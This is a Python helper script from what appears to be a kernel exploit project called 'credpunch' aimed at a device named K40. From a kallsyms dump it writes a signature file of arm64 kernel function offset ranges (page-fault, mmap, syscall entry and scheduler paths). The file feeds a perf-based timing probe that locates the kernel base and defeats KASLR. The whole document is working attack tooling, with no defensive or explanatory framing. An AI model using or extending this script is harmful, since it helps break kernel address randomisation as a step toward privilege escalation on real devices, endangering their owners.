#!/usr/bin/env python3
"""Generate a credpunch GL_SIGFILE for K40 from kallsyms (nm or /proc/kallsyms format)."""
import sys, bisect
nm = sys.argv[1] if len(sys.argv) > 1 else "构建机:/root/k40adapt/kallsyms_nm.txt"
out = sys.argv[2] if len(sys.argv) > 2 else "构建机:/root/k40adapt/exploit-research/k40.sig"
raw = []
for line in open(nm):
    p = line.split()
    if len(p) >= 3:
        try:
            a = int(p[0], 16)
        except ValueError:
            continue
        raw.append((a, p[1], p[2]))
raw.sort()
text = [a for a, t, n in raw if n == "_text"][0]
addrs = sorted({a for a, t, n in raw})
def sym_addr(n):
    for a, t, name in raw:
        if name == n:
            return a
    return None
# Functions expected to execute in credpunch perf_text_base() mmap/touch/munmap loop
# (page faults, anon page alloc/clear, mmap/munmap, syscall/exception entry, sched).
names = """do_mem_abort do_el0_irq_bp_hardening do_el0_ia_bp_hardening el0_da el0_ia el0_sync
el0_svc el1_sync el1_da el1_irq el0_irq el0_irq_naked
do_page_fault handle_mm_fault handle_pte_fault do_wp_page wp_page_copy __do_fault
__pte_alloc free_pgtables unmap_vmas zap_page_range zap_pte_range
do_mmap mmap_region __arm64_sys_mmap __arm64_sys_munmap vm_mmap_pgoff do_munmap unmap_region
__alloc_pages_nodemask get_page_from_freelist __free_pages free_unref_page free_unref_page_list
__mod_zone_page_state lru_cache_add __page_add_new_anon_rmap __page_cache_release
clear_page copy_page __arch_clear_user __arch_copy_from_user
__schedule finish_task_switch __set_task_comm __arm64_sys_prctl""".split()
ranges = []
for n in names:
    a = sym_addr(n)
    if a is None:
        print("missing:", n, file=sys.stderr)
        continue
    j = bisect.bisect_right(addrs, a)
    b = addrs[j] if j < len(addrs) else a + 0x100
    if b <= a:
        b = a + 0x100
    if b - a > 0x40000:
        b = a + 0x40000
    ranges.append((a - text, b - text))
ranges = sorted(set(ranges))
assert len(ranges) <= 0x60, len(ranges)
with open(out, "w") as f:
    for s, e in ranges:
        assert 0 < e - s < 0x40000
        f.write("0x%x 0x%x\n" % (s, e))
print("wrote %d ranges to %s" % (len(ranges), out))
early = 0
for s, e in ranges:
    k = (0x80000 + s) // 0x200000
    if k <= 2:
        print("candidate-generating range off=0x%x..0x%x k=%d" % (s, e, k))
        early += 1
print("candidate-generating ranges:", early)
